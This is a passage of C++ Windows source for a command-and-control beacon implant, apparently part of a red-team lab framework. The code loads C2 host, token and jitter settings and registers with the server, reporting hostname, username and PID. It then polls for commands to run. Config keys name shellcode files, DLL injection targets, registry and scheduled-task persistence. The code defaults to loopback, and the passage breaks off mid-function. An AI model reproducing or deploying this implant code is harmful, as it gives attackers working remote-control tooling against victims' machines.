// 当前 Unix 毫秒时间戳（信封 ts 与日志毫秒部分共用）。
long long unix_now_ms() {
    FILETIME ft;
    GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER ul;
    ul.LowPart = ft.dwLowDateTime;
    ul.HighPart = ft.dwHighDateTime;
    // FILETIME 为 1601-01-01 起的 100ns 计数；减去到 1970-01-01 的偏移后换算为毫秒。
    return static_cast<long long>((ul.QuadPart - 116444736000000000ULL) / 10000ULL);
}

// RFC 3339 UTC 毫秒时间戳，形如 2026-12-22T08:00:00.123Z（带 Z，不用本地时区）。
std::string utc_now_ms_str() {
    SYSTEMTIME st;
    GetSystemTime(&st);  // GetSystemTime 返回 UTC
    char buf[40];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  static_cast<unsigned>(st.wYear), static_cast<unsigned>(st.wMonth), static_cast<unsigned>(st.wDay),
                  static_cast<unsigned>(st.wHour), static_cast<unsigned>(st.wMinute), static_cast<unsigned>(st.wSecond),
                  static_cast<unsigned>(st.wMilliseconds));
    return std::string(buf);
}

// 单行化并按字节截断日志短句（日志字段 msg ≤256 字符、不含换行）。
std::string one_line(const std::string& s) {
    std::string out;
    out.reserve(s.size());
    for (const char c : s) {
        if (c == '\r' || c == '\n') out.push_back(' ');
        else out.push_back(c);
    }
    if (out.size() > 256) {
        size_t cut = 256;
        // 截断点回退到 UTF-8 字符边界，避免产生半个多字节字符。
        while (cut > 0 && (static_cast<unsigned char>(out[cut]) & 0xC0) == 0x80) --cut;
        out.resize(cut);
    }
    return out;
}

// ---------------------------------------------------------------------------
// 五、JSON Lines 日志（D02 第 4 节；输出到 stderr，脱敏：不写令牌、Authorization 头与完整载荷）
// ---------------------------------------------------------------------------
void log_event(const char* level, const char* event, int rc, const std::string& msg,
               const std::string& err = std::string(), long long bytes = -1, long long duration_ms = -1,
               const std::string& remote_addr = std::string()) {
    std::string line;
    line.reserve(256);
    line += "{\"ts\":";
    json_escape(line, utc_now_ms_str());
    line += ",\"level\":";
    json_escape(line, level);
    line += ",\"component\":\"beacon\",\"event\":";
    json_escape(line, event);
    line += ",\"session_id\":";
    json_escape(line, g_session_id);
    line += ",\"task_id\":";
    json_escape(line, g_task_id);
    line += ",\"rc\":";
    line += std::to_string(rc);
    line += ",\"msg\":";
    json_escape(line, one_line(msg));
    if (!err.empty()) {
        line += ",\"err\":";
        json_escape(line, err);
    }
    if (!remote_addr.empty()) {
        line += ",\"remote_addr\":";
        json_escape(line, remote_addr);
    }
    if (bytes >= 0) {
        line += ",\"bytes\":";
        line += std::to_string(bytes);
    }
    if (duration_ms >= 0) {
        line += ",\"duration_ms\":";
        line += std::to_string(duration_ms);
    }
    line += "}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fflush(stderr);
}

// ---------------------------------------------------------------------------
// 六、配置读取、合并与校验（D02 第 2、3 节：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏）
// ---------------------------------------------------------------------------
struct Config {
    std::string c2_host = CSKF_C2_HOST_DEFAULT;
    unsigned int c2_port = static_cast<unsigned int>(CSKF_C2_PORT_DEFAULT);
    std::string uri = CSKF_URI_DEFAULT;
    std::string auth_token;  // 必填，仅来自环境变量或未入库的本地配置；禁止编译进源码
    unsigned int beacon_interval = static_cast<unsigned int>(CSKF_BEACON_INTERVAL_DEFAULT);
    int jitter = static_cast<int>(CSKF_JITTER_DEFAULT);
    unsigned int max_frame = static_cast<unsigned int>(CSKF_MAX_FRAME_DEFAULT);
    long long max_polls = 0;  // 0 表示无限轮询；>0 时完成该轮数的 /poll 后退出 0（便于自检）

    // remote_addr 只写主机:端口，不写 URL userinfo 与路径。
    std::string remote_addr() const { return c2_host + ":" + std::to_string(c2_port); }
};

void print_usage() {
    std::fputs(
        "usage: cskf-beacon [--config PATH] [--c2-host HOST] [--c2-port PORT] [--uri PREFIX]\n"
        "                   [--beacon-interval SEC] [--jitter PCT] [--max-frame BYTES]\n"
        "                   [--max-polls N] [--help]\n"
        "auth token is read from CSKF_AUTH_TOKEN or the JSON config field auth_token only.\n"
        "all values default to an isolated loopback lab (127.0.0.1:8443).\n",
        stdout);
}

// 十进制整数解析：只接受可选负号与数字，拒绝空白、尾随字符与溢出。
bool parse_dec(const std::string& raw, long long& out) {
    if (raw.empty() || raw.size() > 20) return false;
    size_t i = 0;
    if (raw[0] == '-') {
        i = 1;
        if (raw.size() == 1) return false;
    }
    for (size_t k = i; k < raw.size(); ++k) {
        if (raw[k] < '0' || raw[k] > '9') return false;
    }
    errno = 0;
    char* end = nullptr;
    const long long v = std::strtoll(raw.c_str(), &end, 10);
    if (errno == ERANGE || end != raw.c_str() + raw.size()) return false;
    out = v;
    return true;
}

// D02 已知配置字段白名单：读到但不使用的字段不告警；白名单之外的字段记一次 WARN（不打印字段值）。
bool is_known_config_key(const std::string& k) {
    static const char* kKnown[] = {
        "c2_host", "c2_port", "uri", "api_base", "beacon_interval", "jitter", "max_frame", "max_chunk",
        "frame_encoding", "lease_seconds", "max_attempts", "auth_token", "session_id", "task_id", "tls_ca",
        "tls_cert", "tls_key", "tls_pin_sha256", "insecure", "log_file", "log_level", "output_file",
        "shellcode_file", "payload_pe", "host_exe", "dll_path", "target_host", "target_ip", "port",
        "target_pid", "domain", "dns_server", "proxy_url", "listen_host", "local_port", "service_name",
        "reg_path", "schtask_name", "bucket", "queue_url", "topic", "cloud_region"};
    for (const char* kk : kKnown) {
        if (k == kk) return true;
    }
    return false;
}

// 校验：主机名/地址（不含 scheme、端口、路径、空白）；允许 IPv4、域名与 IPv6 字面量中的 ':'。
bool valid_host(const std::string& h) {
    if (h.empty() || h.size() > 253) return false;
    for (const char c : h) {
        const bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
                        c == '.' || c == '-' || c == ':';
        if (!ok) return false;
    }
    return true;
}

// 校验：URI 前缀以 '/' 开头，仅 [A-Za-z0-9._~/-]，长度 1–256，不含 '?' '#'、空白与连续 '//'。
bool valid_uri(const std::string& u) {
    if (u.empty() || u.size() > 256 || u[0] != '/') return false;
    for (size_t i = 0; i < u.size(); ++i) {
        const char c = u[i];
        const bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
                        c == '.' || c == '_' || c == '~' || c == '/' || c == '-';
        if (!ok) return false;
        if (c == '/' && i + 1 < u.size() && u[i + 1] == '/') return false;
    }
    return true;
}

// 校验：令牌 16–256 字符，仅 [A-Za-z0-9._~-]。
bool valid_token(const std::string& t) {
    if (t.size() < 16 || t.size() > 256) return false;
    for (const char c : t) {
        const bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
                        c == '.' || c == '_' || c == '~' || c == '-';
        if (!ok) return false;
    }
    return true;
}

Config load_config(int argc, char** argv) {
    // 1) 解析命令行：只认识本卡列出的参数；未知参数、缺值按 E_ARG 退出 1。
    std::vector<std::pair<std::string, std::string>> cli;
    for (int i = 1; i < argc; ++i) {
        const std::string a = argv[i];
        const bool is_opt = a == "--config" || a == "--c2-host" || a == "--c2-port" || a == "--uri" ||
                            a == "--beacon-interval" || a == "--jitter" || a == "--max-frame" || a == "--max-polls";
        if (!is_opt) fatal(1, "E_ARG", "unknown argument: " + a);
        if (i + 1 >= argc) fatal(1, "E_ARG", "missing value for " + a);
        cli.emplace_back(a, argv[++i]);
    }
    auto cli_get = [&](const std::string& name, std::string& out) -> bool {
        for (const auto& kv : cli) {
            if (kv.first == name) { out = kv.second; return true; }
        }
        return false;
    };
    auto env_get = [](const char* name, std::string& out) -> bool {
        const char* v = std::getenv(name);
        if (!v || !*v) return false;
        out = v;
        return true;
    };

    // 2) 配置路径：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT（默认 ./cskf.json）。
    std::string cfg_path;
    bool cfg_explicit = false;
    if (cli_get("--config", cfg_path)) {
        cfg_explicit = true;
    } else if (env_get("CSKF_CONFIG", cfg_path)) {
        cfg_explicit = true;
    } else {
        cfg_path = CSKF_CONFIG_DEFAULT;
    }

    // 3) 读取 JSON 配置：显式路径不存在退出 1（E_ARG）；默认路径不存在跳过文件层；解析失败退出 3（E_JSON）。
    Json root;
    bool have_json = false;
    const std::wstring cfg_path_w = utf8_to_wide(cfg_path);
    if (!cfg_path_w.empty() && PathFileExistsW(cfg_path_w.c_str())) {
        std::FILE* fp = nullptr;
        if (_wfopen_s(&fp, cfg_path_w.c_str(), L"rb") != 0 || !fp) fatal(1, "E_ARG", "config file is not readable: " + cfg_path);
        std::string raw;
        char buf[4096];
        for (;;) {
            const size_t n = std::fread(buf, 1, sizeof(buf), fp);
            raw.append(buf, n);
            if (raw.size() > kMaxConfigBytes) { std::fclose(fp); fatal(3, "E_JSON", "config file exceeds 1 MiB"); }
            if (n < sizeof(buf)) break;
        }
        std::fclose(fp);
        if (has_utf8_bom(raw)) fatal(3, "E_JSON", "config file has UTF-8 BOM");
        if (!is_valid_utf8(raw)) fatal(3, "E_JSON", "config file is not valid UTF-8");
        std::string perr;
        JsonParser parser(raw);
        if (!parser.parse(root, perr)) fatal(3, "E_JSON", "config JSON error: " + perr);
        if (root.type != Json::OBJ) fatal(3, "E_JSON", "config top-level must be a JSON object");
        have_json = true;
        size_t unknown = 0;
        for (const auto& kv : root.o) {
            if (!is_known_config_key(kv.first)) ++unknown;
        }
        if (unknown > 0) {
            log_event("WARN", "config.unknown", 0, "unknown config fields ignored: " + std::to_string(unknown));
        }
    } else if (cfg_explicit) {
        fatal(1, "E_ARG", "config file not found: " + cfg_path);
    }

    Config cfg;

    // 字符串字段合并：命令行 > 环境变量 > JSON 字段 > 编译默认。JSON 字段类型不符退出 3（E_VERIFY）。
    auto pick_str = [&](const std::string& opt, const char* envname, const char* jkey, const std::string& def) -> std::string {
        std::string v;
        if (cli_get(opt, v)) return v;
        if (env_get(envname, v)) return v;
        if (have_json) {
            const Json* jv = root.find(jkey);
            if (jv) {
                if (jv->type != Json::STR) fatal(3, "E_VERIFY", std::string(jkey) + " must be a string");
                if (!jv->s.empty()) return jv->s;
            }
        }
        return def;
    };

    // 整数字段合并：命令行解析失败退出 1（E_ARG）；环境变量解析失败或 JSON 类型不符退出 3（E_VERIFY）；
    // 最终取值越界退出 1（E_ARG）。仅接受十进制整数（D02 第 3.2 节）。
    auto pick_int = [&](const std::string& opt, const char* envname, const char* jkey, long long def,
                        long long lo, long long hi) -> long long {
        long long v = def;
        bool present = false;
        std::string raw;
        if (cli_get(opt, raw)) {
            if (!parse_dec(raw, v)) fatal(1, "E_ARG", "invalid value for " + opt);
            present = true;
        } else if (env_get(envname, raw)) {
            if (!parse_dec(raw, v)) fatal(3, "E_VERIFY", std::string(envname) + " is not a decimal integer");
            present = true;
        } else if (have_json) {
            const Json* jv = root.find(jkey);
            if (jv) {
                if (jv->type != Json::NUM || !jv->is_int) fatal(3, "E_VERIFY", std::string(jkey) + " must be an integer");
                v = jv->i;
                present = true;
            }
        }
        if (!present) v = def;
        if (v < lo || v > hi) fatal(1, "E_ARG", std::string(jkey) + " out of range");
        return v;
    };

    cfg.c2_host = pick_str("--c2-host", "CSKF_C2_HOST", "c2_host", CSKF_C2_HOST_DEFAULT);
    cfg.c2_port = static_cast<unsigned int>(pick_int("--c2-port", "CSKF_C2_PORT", "c2_port", CSKF_C2_PORT_DEFAULT, 1, 65535));
    cfg.uri = pick_str("--uri", "CSKF_URI", "uri", CSKF_URI_DEFAULT);
    cfg.beacon_interval = static_cast<unsigned int>(pick_int("--beacon-interval", "CSKF_BEACON_INTERVAL", "beacon_interval", CSKF_BEACON_INTERVAL_DEFAULT, 1, 86400));
    cfg.jitter = static_cast<int>(pick_int("--jitter", "CSKF_JITTER", "jitter", CSKF_JITTER_DEFAULT, 0, 90));
    cfg.max_frame = static_cast<unsigned int>(pick_int("--max-frame", "CSKF_MAX_FRAME", "max_frame", CSKF_MAX_FRAME_DEFAULT, 1024, 4194304));

    // 令牌：只从 CSKF_AUTH_TOKEN 或 JSON auth_token 读取（不接受命令行，避免进程列表泄露）；
    // 空字符串视为未设置；不写编译期默认宏，不写日志。
    {
        std::string tok;
        if (env_get("CSKF_AUTH_TOKEN", tok)) {
            cfg.auth_token = tok;
        } else if (have_json) {
            const Json* jv = root.find("auth_token");
            if (jv) {
                if (jv->type != Json::STR) fatal(3, "E_VERIFY", "auth_token must be a string");
                if (!jv->s.empty()) cfg.auth_token = jv->s;
            }
        }
    }

    // --max-polls：程序自定义的自检参数（非 D02 占位符），N=0 表示不限制；缺省 0。
    {
        std::string raw;
        if (cli_get("--max-polls", raw)) {
            long long v = 0;
            if (!parse_dec(raw, v) || v < 0) fatal(1, "E_ARG", "--max-polls must be a non-negative integer");
            cfg.max_polls = v;
        }
    }

    // 4) 校验最终配置：必填缺失、越界或格式不符按 E_ARG 退出 1。
    if (!valid_host(cfg.c2_host)) fatal(1, "E_ARG", "c2_host format is invalid (host only, no scheme/port/path)");
    if (!valid_uri(cfg.uri)) fatal(1, "E_ARG", "uri must start with '/' and contain only [A-Za-z0-9._~/-] without '//'");
    // 去掉末尾 '/'（保留根路径 "/"），避免拼接端点时出现 '//'。
    while (cfg.uri.size() > 1 && cfg.uri.back() == '/') cfg.uri.pop_back();
    if (cfg.auth_token.empty()) fatal(1, "E_ARG", "auth_token is required (set CSKF_AUTH_TOKEN or JSON auth_token)");
    if (!valid_token(cfg.auth_token)) fatal(1, "E_ARG", "auth_token format invalid: length 16-256 and [A-Za-z0-9._~-] only");

    // 记录合并结果（不含令牌）；配置来源仅记路径是否存在。
    log_event("INFO", "config.loaded", 0,
              "config loaded: host=" + cfg.c2_host + " port=" + std::to_string(cfg.c2_port) +
                  " uri=" + cfg.uri + " interval=" + std::to_string(cfg.beacon_interval) +
                  " jitter=" + std::to_string(cfg.jitter) + " max_frame=" + std::to_string(cfg.max_frame) +
                  " config_file=" + (have_json ? "yes" : "no") + " auth_token=***",
              "", -1, -1, cfg.remote_addr());
    return cfg;
}

// ---------------------------------------------------------------------------
// 七、WinHTTP 请求封装（POST JSON；处理超时、状态码、响应读取与 Retry-After）
// ---------------------------------------------------------------------------
struct HttpResult {
    bool ok = false;            // WinHTTP 调用是否成功走到响应头（HTTP 4xx/5xx 仍为 true）
    DWORD winerr = 0;           // ok=false 时的 GetLastError()
    int status = 0;             // HTTP 状态码
    std::string body;           // 响应体（最多 <MAX_FRAME> 字节）
    bool too_large = false;     // Content-Length 或实际读取超过 <MAX_FRAME>
    int retry_after_s = 0;      // 429/503 的 Retry-After（秒，1–300）
};

// 发送一次 POST JSON 请求。
// 说明：WinHttpConnect 只指定逻辑目标，TCP/TLS 连接由 WinHttpSendRequest/WinHttpReceiveResponse
// 按需建立；网络错误时关闭本次请求句柄，下一次请求会重新建连。
HttpResult http_post(HINTERNET hConnect, const Config& cfg, const std::string& endpoint, const std::string& body) {
    HttpResult out;
    const std::wstring path_w = utf8_to_wide(cfg.uri + endpoint);
    // WINHTTP_FLAG_SECURE：D04 服务端只提供 HTTPS，本卡使用 WinHTTP 的 TLS 通道（证书按系统信任库校验）。
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", path_w.c_str(), nullptr, WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!hRequest) {
        out.winerr = GetLastError();
        return out;
    }

    // 请求头：Authorization 只在内存中拼装，不写日志；拼装完成后立即清零临时缓冲区。
    std::wstring token_w = utf8_to_wide(cfg.auth_token);
    std::wstring headers = L"Content-Type: application/json; charset=utf-8\r\n"
                           L"Accept: application/json\r\n"
                           L"Authorization: Bearer " + token_w + L"\r\n";
    const BOOL hdr_ok = WinHttpAddRequestHeaders(hRequest, headers.c_str(), static_cast<DWORD>(-1),
                                                 WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);
    const DWORD hdr_err = hdr_ok ? 0 : GetLastError();
    SecureZeroMemory(&token_w[0], token_w.size() * sizeof(wchar_t));
    SecureZeroMemory(&headers[0], headers.size() * sizeof(wchar_t));
    token_w.clear();
    headers.clear();
    if (!hdr_ok) {
        out.winerr = hdr_err;
        WinHttpCloseHandle(hRequest);
        return out;
    }

    // 发送请求：lpOptional 指向 JSON 请求体，dwTotalLength 同时作为 Content-Length。
    // 请求体缓冲区（body）在调用方保持有效，直到 WinHttpReceiveResponse 完成。
    LPVOID optional = body.empty() ? static_cast<LPVOID>(WINHTTP_NO_REQUEST_DATA) : static_cast<LPVOID>(const_cast<char*>(body.data()));
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, optional,
                            static_cast<DWORD>(body.size()), static_cast<DWORD>(body.size()), 0)) {
        out.winerr = GetLastError();
        WinHttpCloseHandle(hRequest);
        return out;
    }
    // 等待响应头；返回 TRUE 后状态码与响应头才可查询，之后才能调用 WinHttpReadData。
    if (!WinHttpReceiveResponse(hRequest, nullptr)) {
        out.winerr = GetLastError();
        WinHttpCloseHandle(hRequest);
        return out;
    }

    // 查询 HTTP 状态码（WINHTTP_QUERY_FLAG_NUMBER 以 DWORD 返回）。
    DWORD status = 0;
    DWORD status_size = sizeof(status);
    if (!WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                             WINHTTP_HEADER_NAME_BY_INDEX, &status, &status_size, WINHTTP_NO_HEADER_INDEX)) {
        out.winerr = GetLastError();
        WinHttpCloseHandle(hRequest);
        return out;
    }
    out.status = static_cast<int>(status);

    // Content-Length 预检：声明的字节数超过 <MAX_FRAME> 时不读取响应体，防止内存放大。
    DWORD content_length = 0;
    DWORD content_length_size = sizeof(content_length);
    if (WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_CONTENT_LENGTH | WINHTTP_QUERY_FLAG_NUMBER,
                            WINHTTP_HEADER_NAME_BY_INDEX, &content_length, &content_length_size,
                            WINHTTP_NO_HEADER_INDEX)) {
        if (content_length > cfg.max_frame) {
            out.too_large = true;
            out.ok = true;
            WinHttpCloseHandle(hRequest);
            return out;
        }
    }

    // 读取响应体：循环 WinHttpReadData，返回 0 字节表示响应结束（同步模式语义同 EOF）；
    // 累计字节超过 <MAX_FRAME> 立即停止读取并按 E_FRAME 处理。204/304 无响应体，直接跳过。
    if (out.status != 204 && out.status != 304) {
        std::vector<char> buf(kReadChunk);
        for (;;) {
            DWORD got = 0;
            if (!WinHttpReadData(hRequest, buf.data(), static_cast<DWORD>(buf.size()), &got)) {
                out.winerr = GetLastError();
                WinHttpCloseHandle(hRequest);
                return out;
            }
            if (got == 0) break;
            if (out.body.size() + got > cfg.max_frame) {
                out.too_large = true;
                break;
            }
            out.body.append(buf.data(), got);
        }
    }

    // Retry-After：仅 429/503 读取；只接受十进制整数秒，限制在 1–300 秒；缺失或无法解析时保持 0。
    if (out.status == 429 || out.status == 503) {
        wchar_t ra[64];
        ra[0] = L'\0';
        DWORD ra_size = sizeof(ra);
        if (WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_CUSTOM, L"Retry-After", ra, &ra_size, WINHTTP_NO_HEADER_INDEX)) {
            const long sec = std::wcstol(ra, nullptr, 10);
            if (sec > 0) out.retry_after_s = static_cast<int>(std::min<long>(sec, 300));
        }
    }

    out.ok = true;
    WinHttpCloseHandle(hRequest);
    return out;
}

// ---------------------------------------------------------------------------
// 八、响应解析辅助
// ---------------------------------------------------------------------------

// 解析 JSON 对象响应体：检查空体、BOM、UTF-8、语法与顶层类型；失败返回 false 并写 err。
bool parse_json_object(const std::string& body, Json& out, std::string& err) {
    if (body.empty()) { err = "empty response body"; return false; }
    if (has_utf8_bom(body)) { err = "UTF-8 BOM is not allowed"; return false; }
    if (!is_valid_utf8(body)) { err = "response body is not valid UTF-8"; return false; }
    JsonParser parser(body);
    if (!parser.parse(out, err)) return false;
    if (out.type != Json::OBJ) { err = "top-level JSON is not an object"; return false; }
    return true;
}

// 解析 D03/D04 的 error 信封：type="error"，顶层 err（大写短码）、rc（0–4）、data（字符串）。
// 失败时返回 false，调用方按 HTTP 状态码兜底映射短码。
bool parse_error_envelope(const std::string& body, std::string& err_code, int& rc, std::string& data) {
    Json root;
    std::string perr;
    if (!parse_json_object(body, root, perr)) return false;
    const Json* t = root.find("type");
    const Json* e = root.find("err");
    const Json* r = root.find("rc");
    const Json* d = root.find("data");
    if (!t || t->type != Json::STR || t->s != "error") return false;
    if (!e || e->type != Json::STR || e->s.empty()) return false;
    if (!r || r->type != Json::NUM || !r->is_int || r->i < 0 || r->i > 4) return false;
    if (!d || d->type != Json::STR) return false;
    err_code = e->s;
    rc = static_cast<int>(r->i);
    data = d->s;
    return true;
}

// 休眠分片（每片 ≤200ms）以便 Ctrl+C 后快速退出；ms 为总毫秒数。
void sleep_interruptible(long long ms) {
    const long long end = static_cast<long long>(GetTickCount64()) + ms;
    for (;;) {
        if (g_stop) return;
        const long long now = static_cast<long long>(GetTickCount64());
        if (now >= end) return;
        const long long remain = end - now;
        Sleep(static_cast<DWORD>(std::min<long long>(remain, 200)));
    }
}

// 指数退避：第 1 次 2s、第 2 次 4s、第 3 次 8s……上限 60s；用于重连与临时性错误重试。
long long backoff_ms(int attempt) {
    if (attempt < 1) attempt = 1;
    const int shift = std::min(attempt - 1, 5);
    long long ms = static_cast<long long>(kBackoffBaseMs) << shift;
    if (ms > kBackoffCapMs) ms = kBackoffCapMs;
    return ms;
}

// 实际休眠时长：interval × (1 ± jitter/100) 秒；抖动在 [-jitter, +jitter] 内均匀取整数百分比。
// 例：interval=60、jitter=20 时实际间隔在 48–72 秒之间，下界不低于 10%（jitter 上限 90）。
long long compute_sleep_ms(unsigned int interval_s, int jitter_pct) {
    if (jitter_pct <= 0) return static_cast<long long>(interval_s) * 1000;
    static std::mt19937_64 rng(static_cast<unsigned long long>(GetTickCount64()) ^
                               (static_cast<unsigned long long>(GetCurrentProcessId()) << 32) ^
                               static_cast<unsigned long long>(std::random_device{}()));
    std::uniform_int_distribution<int> dist(-jitter_pct, jitter_pct);
    const int delta = dist(rng);
    const long long ms = static_cast<long long>(interval_s) * 1000 * (100 + delta) / 100;
    return ms > 0 ? ms : 1000;
}

// ---------------------------------------------------------------------------
// 九、本机注册信息（implant_id / hostname / username）
// ---------------------------------------------------------------------------
// 清理控制字符并限制长度，避免把换行等字符写进注册 JSON 字段。
std::string sanitize_text(const std::string& in, size_t max_len) {
    std::string out;
    for (const unsigned char c : in) {
        if (out.size() >= max_len) break;
        if (c < 0x20 || c == 0x7f) out.push_back('_');
        else out.push_back(static_cast<char>(c));
    }
    if (out.empty()) out = "lab";
    return out;
}

std::string get_hostname() {
    wchar_t buf[256];
    DWORD n = 256;
    if (!GetComputerNameW(buf, &n)) return std::string("lab-host");
    return sanitize_text(wide_to_utf8(std::wstring(buf, n)), 255);
}

std::string get_username() {
    wchar_t buf[256];
    DWORD n = 256;
    if (!GetUserNameW(buf, &n)) return std::string("labuser");
    if (n > 0) --n;  // GetUserNameW 返回的长度包含结尾 NUL
    return sanitize_text(wide_to_utf8(std::wstring(buf, n)), 128);
}

// FNV-1a 64 位哈希：把主机名与用户名派生为稳定的 implant_id（imp- + 16 位十六进制）；
// 同一靶机重启后复用同一个 sid（D04 第 3.3 节），仅用于隔离靶场自检。
std::string make_implant_id(const std::string& hostname, const std::string& username) {
    unsigned long long h = 1469598103934665603ULL;
    const std::string seed = hostname + "|" + username;
    for (const unsigned char c : seed) {
        h ^= c;
        h *= 1099511628211ULL;
    }
    char buf[32];
    std::snprintf(buf, sizeof(buf), "imp-%016llx", h);
    return std::string(buf);
}

// ---------------------------------------------------------------------------
// 十、/register：独立 JSON 对象（不是信封），Bearer 鉴权，成功返回 sid
// ---------------------------------------------------------------------------
std::string build_register_body(const Config& cfg, const std::string& implant_id, const std::string& hostname,
                                const std::string& username) {
    Json root = Json::make_obj();
    root.set("v", Json::make_int(1));
    root.set("implant_id", Json::make_str(implant_id));
    root.set("hostname", Json::make_str(hostname));
    root.set("username", Json::make_str(username));
    root.set("os", Json::make_str("windows"));
#ifdef _WIN64
    root.set("arch", Json::make_str("x64"));
#else
    root.set("arch", Json::make_str("x86"));
#endif
    root.set("pid", Json::make_int(static_cast<long long>(GetCurrentProcessId())));
    root.set("interval", Json::make_int(static_cast<long long>(cfg.beacon_interval)));
    root.set("jitter", Json::make_int(static_cast<long long>(cfg.jitter)));
    std::string out;
    json_dump(root, out);
    return out;
}

// 解析注册响应 200 的独立 JSON：{v, sid, interval, jitter, max_frame, server_ts, lease_seconds}；
// 任一字段缺失或非法均视为服务端协议违反，按 E_VERIFY 退出 3。
void parse_register_response(const std::string& body, Config& cfg, std::string& sid_out) {
    Json root;
    std::string perr;
    if (!parse_json_object(body, root, perr)) fatal(3, "E_JSON", "register response: " + perr);
    const Json* jv = root.find("v");
    if (!jv || jv->type != Json::NUM || !jv->is_int || jv->i != 1) fatal(3, "E_VERSION", "register response v must be 1");
    const Json* jsid = root.find("sid");
    if (!jsid || jsid->type != Json::STR || !is_hex16(jsid->s)) fatal(3, "E_VERIFY", "register response sid is not 16 lowercase hex chars");
    auto req_int = [&](const char* key, long long lo, long long hi) -> long long {
        const Json* j = root.find(key);
        if (!j || j->type != Json::NUM || !j->is_int) fatal(3, "E_VERIFY", std::string("register response missing integer ") + key);
        if (j->i < lo || j->i > hi) fatal(3, "E_VERIFY", std::string("register response ") + key + " out of range");
        return j->i;
    };
    const long long interval = req_int("interval", 1, 86400);
    const long long jitter = req_int("jitter", 0, 90);
    const long long max_frame = req_int("max_frame", 1024, 4194304);
    (void)req_int("server_ts", 0, 9007199254740991LL);   // 仅校验存在与范围；本卡不据此校时
    (void)req_int("lease_seconds", 1, 3600);             // 租约由服务端管理，本卡记录但不使用
    // 采用服务端回显的生效参数：后续休眠与帧上限按此计算（D04 第 3.2 节）。
    cfg.beacon_interval = static_cast<unsigned int>(interval);
    cfg.jitter = static_cast<int>(jitter);
    cfg.max_frame = static_cast<unsigned int>(max_frame);
    sid_out = jsid->s;
}

void do_register(HINTERNET hConnect, Config& cfg) {
    const std::string hostname = get_hostname();
    const std::string username = get_username();
    const std::string implant_id = make_implant_id(hostname, username);
    const std::string body = build_register_body(cfg, implant_id, hostname, username);
    int failures = 0;
    for (;;) {
        if (g_stop) fatal(0, "E_OK", "stopped before register");
        const ULONGLONG t0 = GetTickCount64();
        HttpResult r = http_post(hConnect, cfg, "/register", body);
        const long long dur = static_cast<long long>(GetTickCount64() - t0);

        if (!r.ok) {
            // 本地网络/超时/TLS 错误：E_VERIFY（证书）立即退出 3；其余计失败次数并退避重试，达上限退出 2。
            const std::string code = winhttp_err_code(r.winerr);
            const int rc = rc_for_err(code);
            log_event("ERROR", "register.error", rc, "register request failed",
                      code + ": winhttp error " + std::to_string(r.winerr), -1, dur, cfg.remote_addr());
            if (rc == 3) fatal(3, code, "TLS certificate verification failed during register");
            if (++failures >= kMaxConsecutiveFailures) fatal(2, code, "register failed after retries");
            sleep_interruptible(backoff_ms(failures));
            continue;
        }

        if (r.status == 200) {
            if (r.too_large) fatal(3, "E_FRAME", "register response exceeds max_frame");
            std::string sid;
            parse_register_response(r.body, cfg, sid);
            g_session_id = sid;  // 后续 beacon/result 信封的 sid 使用该值
            log_event("INFO", "register.ok", 0, "session registered", "", static_cast<long long>(r.body.size()), dur, cfg.remote_addr());
            return;
        }

        // 非 200：错误响应体应为 error 信封；解析失败时按 HTTP 状态码兜底。
        std::string ecode;
        int erc = 0;
        std::string emsg;
        if (!parse_error_envelope(r.body, ecode, erc, emsg)) {
            ecode = r.too_large ? "E_FRAME" : err_from_status(r.status);
            erc = rc_for_err(ecode);
        }
        log_event("WARN", "register.rejected", erc, "register rejected by server",
                  ecode + ": http " + std::to_string(r.status), static_cast<long long>(r.body.size()), dur, cfg.remote_addr());
        if (ecode == "E_AUTH" || ecode == "E_PERM" || r.status == 401) {
            fatal(4, ecode == "E_PERM" ? "E_PERM" : "E_AUTH", "register authentication failed");
        }
        if (r.status == 429 || r.status >= 500) {
            // 临时性拒绝：按 Retry-After 或指数退避后重试，达上限退出 2。
            if (++failures >= kMaxConsecutiveFailures) fatal(2, ecode, "register rejected repeatedly");
            const long long wait_ms = r.retry_after_s > 0 ? static_cast<long long>(r.retry_after_s) * 1000 : backoff_ms(failures);
            sleep_interruptible(wait_ms);
            continue;
        }
        // 其余 4xx（400/404/409/413 等）：配置、路径或协议错误，按短码分类退出。
        fatal(erc, ecode, "register rejected: " + emsg);
    }
}

// ---------------------------------------------------------------------------
// 十一、/poll：发送 beacon 信封，204 无任务，200 解析 task 信封（data.command/args/timeout_s）
// ---------------------------------------------------------------------------
struct TaskInfo {
    std::string tid;
    std::string command;
    std::vector<std::string> args;
    int timeout_s = 30;
};

enum class PollOutcome {
    Empty,         // 204：无任务，正常休眠后继续轮询
    Task,          // 200：解析到一条 v1 单分片任务
    Retry,         // 超时/网络错误/429/5xx：退避后重试 /poll
    NeedRegister   // 404（E_NOT_FOUND）：会话未注册或已关闭，清空 sid 重新 /register
};

std::string build_beacon_body(const std::string& sid, bool has_last_rc, int last_rc) {
    Json b = Json::make_obj();
    b.set("v", Json::make_int(1));
    b.set("type", Json::make_str("beacon"));
    b.set("sid", Json::make_str(sid));
    b.set("tid", Json::make_str(""));
    b.set("seq", Json::make_int(0));
    b.set("total", Json::make_int(1));
    b.set("enc", Json::make_str("json"));
    b.set("ts", Json::make_int(unix_now_ms()));
    // data 为 beacon 状态对象（D03 第 3.4 节 / D04 第 4 节）：status 必选，load、last_rc 可选。
    Json data = Json::make_obj();
